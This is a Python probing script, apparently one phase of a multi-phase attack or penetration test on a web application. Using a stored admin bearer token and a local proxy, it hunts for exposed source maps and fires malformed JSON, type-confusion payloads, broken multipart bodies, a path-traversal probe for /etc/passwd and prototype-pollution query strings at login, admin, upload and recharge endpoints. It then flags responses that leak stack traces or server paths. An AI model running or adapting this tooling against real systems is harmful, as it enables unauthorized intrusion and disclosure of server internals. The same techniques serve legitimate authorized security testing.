#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase21b: source-map discovery + error/stack/path disclosure probing (raw malformed JSON, type confusion, decode errors)."""
import json, os, re, sys, time, urllib.request, urllib.error
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
import bbr_client
from bbr_client import send, jbody, BASE, UA, _opener, CTX
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
out = {"sourcemaps": [], "errors": []}


def raw(method, path, body: bytes, ctype, token=None, timeout=25):
    url = BASE.rstrip("/") + path
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Origin": BASE.rstrip("/"),
         "Content-Type": ctype, "Content-Length": str(len(body))}
    if token:
        h["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=body, headers=h, method=method)
    op = _opener(P)
    t0 = time.time()
    try:
        with op.open(req, timeout=timeout) as r:
            b = r.read()
            return {"status": r.status, "len": len(b), "ms": int((time.time() - t0) * 1000),
                    "body": b[:2000].decode("utf-8", "replace")}
    except urllib.error.HTTPError as e:
        b = e.read()
        return {"status": e.code, "len": len(b), "ms": int((time.time() - t0) * 1000),
                "body": b[:2000].decode("utf-8", "replace")}
    except Exception as e:
        return {"status": -1, "len": 0, "ms": int((time.time() - t0) * 1000), "body": "%s: %s" % (type(e).__name__, e)}


# ---------- 1. source maps ----------
r = send("GET", "/", proxy=P, timeout=25)
html = (r.get("body") or b"").decode("utf-8", "replace")
assets = sorted(set(re.findall(r'(?:src|href)="([^"]+\.(?:js|css))"', html)))
assets = [a if a.startswith("http") or a.startswith("/") else "/" + a for a in assets]
print("assets in index.html:", len(assets), assets[:8], flush=True)
out["assets"] = assets
for a in assets:
    path = a.replace(BASE, "") if a.startswith("http") else a
    # look for inline sourceMappingURL in the asset
    ra = send("GET", path, proxy=P, timeout=25)
    ab = ra.get("body") or b""
    m = re.search(rb"sourceMappingURL=([^\s*/]+)", ab[-3000:])
    if m:
        print("sourceMappingURL found in", path, m.group(1), flush=True)
    map_path = path + ".map"
    rm = send("GET", map_path, proxy=P, timeout=25)
    mb = rm.get("body") or b""
    rec = {"asset": path, "map_path": map_path, "status": rm.get("status"), "len": len(mb),
           "ctype": (rm.get("headers") or {}).get("content-type", ""),
           "preview": mb[:120].decode("utf-8", "replace") if rm.get("status") == 200 else ""}
    out["sourcemaps"].append(rec)
    if rm.get("status") == 200 and len(mb) > 500:
        print("MAP HIT", map_path, len(mb), flush=True)
        open(os.path.join(HERE, "evidence", "p21_map_" + os.path.basename(map_path)), "wb").write(mb)
    print("map", rm.get("status"), len(mb), map_path, flush=True)

# ---------- 2. malformed JSON / parser errors ----------
POST_ROUTES = ["/api/auth/login", "/api/auth/verify-second-password", "/api/meeting/create",
               "/api/meeting-app/config", "/api/meeting-app/generate", "/api/caiji/xianyu",
               "/api/caiji/jiaoyiyou", "/api/order/upload-remote-image", "/api/settings",
               "/api/domain/bind", "/api/upload", "/api/admin/upload", "/api/recharge/create"]
for path in POST_ROUTES:
    for label, body, ctype in [
        ("bad_json", b"{", "application/json"),
        ("bad_json2", b'{"a":}', "application/json"),
        ("empty_json", b"", "application/json"),
    ]:
        res = raw("POST", path, body, ctype, token=T)
        rec = {"probe": label, "path": path, "status": res["status"], "len": res["len"], "body": res["body"][:400]}
        out["errors"].append(rec)
        flag = ""
        low = (res["body"] or "").lower()
        if any(k in low for k in ("stack", "node_modules", "/www/", "/root/", "/opt/", "/home/", " at ")) or res["status"] >= 500:
            flag = "  <<< STACK?"
        print("json", label, path, res["status"], res["len"], res["body"][:100].replace("\n", " "), flag, flush=True)
        time.sleep(0.08)

# ---------- 3. type confusion on JSON fields ----------
CASES = [
    ("/api/caiji/xianyu", {"url": {"a": 1}}), ("/api/caiji/xianyu", {"url": ["http://example.com"]}),
    ("/api/caiji/xianyu", {"url": 123}), ("/api/caiji/xianyu", {"url": True}),
    ("/api/meeting-app/config", {"meetingId": {"a": 1}}), ("/api/meeting-app/config", {"meetingId": ["x"]}),
    ("/api/meeting-app/config", {"meetingId": 12345}),
    ("/api/meeting-app/generate", {"meetingId": {"a": 1}}), ("/api/meeting-app/generate", {"meetingId": ["x"]}),
    ("/api/meeting-app/generate", {"meetingId": None}),
    ("/api/meeting/create", {"password": {"a": 1}}), ("/api/meeting/create", {"password": ["1111"]}),
    ("/api/meeting/create", {"password": 1111}),
    ("/api/auth/login", {"account": {"a": 1}, "password": "x"}),
    ("/api/auth/login", {"account": ["kftzc"], "password": ["x"]}),
    ("/api/auth/login", {"account": "kftzc", "password": {"a": 1}}),
    ("/api/order/upload-remote-image", {"url": {"a": 1}}),
    ("/api/order/upload-remote-image", {"url": ["http://example.com/a.png"]}),
]
for path, jb in CASES:
    res = raw("POST", path, json.dumps(jb).encode(), "application/json", token=T)
    rec = {"probe": "type_confusion", "path": path, "body_sent": jb, "status": res["status"], "len": res["len"], "body": res["body"][:400]}
    out["errors"].append(rec)
    low = (res["body"] or "").lower()
    flag = ""
    if any(k in low for k in ("stack", "node_modules", "/www/", "/root/", "/opt/", "/home/", " at ")) or res["status"] >= 500:
        flag = "  <<< STACK?"
    print("type", path, json.dumps(jb, ensure_ascii=False)[:50], res["status"], res["body"][:110].replace("\n", " "), flag, flush=True)
    time.sleep(0.08)

# ---------- 4. decode / path-param / query edge cases ----------
EDGES = [
    "/api/meeting-app/status/%",
    "/api/meeting-app/status/%E0%A4%A",
    "/api/meeting-app/status/%c0%af",
    "/api/meeting-app/status/..%2f..%2f..%2fetc%2fpasswd",
    "/api/order/image/%",
    "/api/chat/image/%E0%A4%A",
    "/api/q7k2%",
    "/api/settings?__proto__[q7k2]=1",
    "/api/settings?constructor[prototype][q7k2]=1",
    "/api/order/list?page[]=1&limit[]=2",
    "/api/order/list?page=1&limit=999999999999999999999",
    "/api/admin/users?page[toString]=1",
    "/api/auth/me?token[]=x",
    "/api/caiji/xianyu",
]
for path in EDGES:
    res = send("GET", path, token=T, proxy=P, timeout=25)
    b = (res.get("body") or b"")[:400].decode("utf-8", "replace")
    rec = {"probe": "edge_get", "path": path, "status": res.get("status"), "len": len(res.get("body") or b""), "body": b}
    out["errors"].append(rec)
    low = b.lower()
    flag = ""
    if any(k in low for k in ("stack", "node_modules", "/www/", "/root/", "/opt/", "/home/", " at ")) or (res.get("status") or 0) >= 500:
        flag = "  <<< STACK?"
    print("edge", path[:60], res.get("status"), len(res.get("body") or b""), b[:100].replace("\n", " "), flag, flush=True)
    time.sleep(0.08)

# ---------- 5. malformed multipart ----------
for path in ["/api/upload", "/api/admin/upload", "/api/admin/upload", "/api/meeting-app/config"]:
    res = raw("POST", path, b"--x\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a.txt\"\r\n\r\nabc", "multipart/form-data; boundary=x", token=T)
    rec = {"probe": "bad_multipart", "path": path, "status": res["status"], "len": res["len"], "body": res["body"][:300]}
    out["errors"].append(rec)
    low = (res["body"] or "").lower()
    flag = "  <<< STACK?" if any(k in low for k in ("stack", "node_modules", "/www/", " at ")) or res["status"] >= 500 else ""
    print("multipart", path, res["status"], res["body"][:120].replace("\n", " "), flag, flush=True)
    time.sleep(0.08)

# summary: any stack markers
marks = [e for e in out["errors"] if any(k in (e.get("body") or "").lower() for k in ("stack", "node_modules", "/www/", "/root/", "/opt/", "/home/", " at ")) or (e.get("status") or 0) >= 500]
print("STACK_MARKERS:", len(marks), flush=True)
out["stack_markers"] = marks
json.dump(out, open(os.path.join(HERE, "evidence", "p21b_sourcemap_error_probe.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved", flush=True)
